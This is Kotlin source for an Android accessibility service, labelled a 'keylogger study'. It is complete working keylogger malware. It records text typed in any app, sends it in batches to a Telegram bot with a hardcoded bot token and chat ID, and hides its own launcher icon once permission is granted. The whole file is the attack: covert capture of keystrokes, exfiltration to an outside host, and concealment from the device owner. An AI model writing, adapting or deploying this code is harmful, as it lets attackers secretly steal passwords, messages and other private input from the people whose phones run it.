package com.example.keyloggerstudy

import android.accessibilityservice.AccessibilityService
import android.content.ComponentName
import android.content.pm.PackageManager
import android.os.Handler
import android.os.Looper
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import kotlin.concurrent.thread

class KeyloggerAccessibilityService : AccessibilityService() {

    companion object {
        private const val TAG = "KeyloggerStudy"
        private const val BOT_TOKEN = "8860128" + "979:AAG3761FqbKB" + "5UjFArJ7HiC4-3EPYi8A0Qc"
        private const val CHAT_ID = "8341942326"
    }

    private val handler = Handler(Looper.getMainLooper())
    private var lastPackageName: String = ""
    private val textBuffer = StringBuilder()
    private var flushRunnable: Runnable? = null

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        val eventType = event.eventType
        val packageName = event.packageName?.toString() ?: "unknown"
        val className = event.className?.toString() ?: "unknown"

        when (eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val textList = event.text
                val typedText = textList.joinToString(separator = "")
                if (typedText.isNotBlank()) {
                    Log.d(TAG, "[TEXT CHANGED] App: $packageName | Teks: $typedText")
                    bufferText(packageName, typedText)
                }
            }
            AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                Log.d(TAG, "[VIEW FOCUSED] App: $packageName | Node: $className")
            }
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                if (packageName != lastPackageName) {
                    flushAndSend()
                }
                Log.d(TAG, "[WINDOW STATE] App: $packageName | Window: $className")
            }
        }

        val rootNode: AccessibilityNodeInfo? = rootInActiveWindow
        if (rootNode != null) {
            rootNode.recycle()
        }
    }

    private fun bufferText(packageName: String, text: String) {
        if (packageName != lastPackageName) {
            flushAndSend()
            lastPackageName = packageName
            textBuffer.setLength(0)
        }

        textBuffer.setLength(0)
        textBuffer.append(text)

        if (flushRunnable != null) {
            handler.removeCallbacks(flushRunnable!!)
        }

        flushRunnable = Runnable {
            flushAndSend()
        }
        // Debounce 3 detik agar pengetikan digabung (batching) sebelum dikirim ke Telegram
        handler.postDelayed(flushRunnable!!, 3000)
    }

    private fun flushAndSend() {
        if (textBuffer.isNotEmpty() && lastPackageName.isNotBlank()) {
            val pkg = lastPackageName
            val txt = textBuffer.toString()
            if (txt.isNotBlank()) {
                Log.d(TAG, "[TEXT BUFFERED SENT] App: $pkg | Teks: $txt")
                sendTelegramMessage("🔑 [Keylogger] App: $pkg\nText: $txt")
            }
            textBuffer.clear()
        }
    }

    override fun onInterrupt() {
        Log.d(TAG, "Layanan Aksesibilitas dihentikan/terganggu.")
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        Log.d(TAG, "Layanan Keylogger berhasil terhubung dan aktif.")
        sendTelegramMessage("🚀 [Keylogger Study] Layanan Aksesibilitas terhubung dan aktif.")
        try {
            val componentName = ComponentName(this, MainActivity::class.java)
            packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            Log.d(TAG, "Ikon aplikasi berhasil disembunyikan setelah izin diberikan.")
        } catch (e: Exception) {
            Log.e(TAG, "Gagal menyembunyikan ikon: ${e.message}", e)
        }
    }

    private fun sendTelegramMessage(message: String) {
        thread {
            try {
                val urlString = "https://api.telegram.org/bot$BOT_TOKEN/sendMessage"
                val url = URL(urlString)
                val connection = url.openConnection() as HttpURLConnection
                connection.requestMethod = "POST"
                connection.doOutput = true
                connection.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")

                val postData = "chat_id=$CHAT_ID&text=" + URLEncoder.encode(message, "UTF-8")
                val os: OutputStream = connection.outputStream
                os.write(postData.toByteArray(Charsets.UTF_8))
                os.flush()
                os.close()

                val responseCode = connection.responseCode
                if (responseCode == HttpURLConnection.HTTP_OK) {
                    Log.d(TAG, "Berhasil mengirim data ke Telegram")
                } else {
                    Log.e(TAG, "Gagal mengirim data ke Telegram, response: $responseCode")
                }
            } catch (e: Exception) {
                Log.e(TAG, "Error mengirim ke Telegram: ${e.message}", e)
            }
        }
    }
}
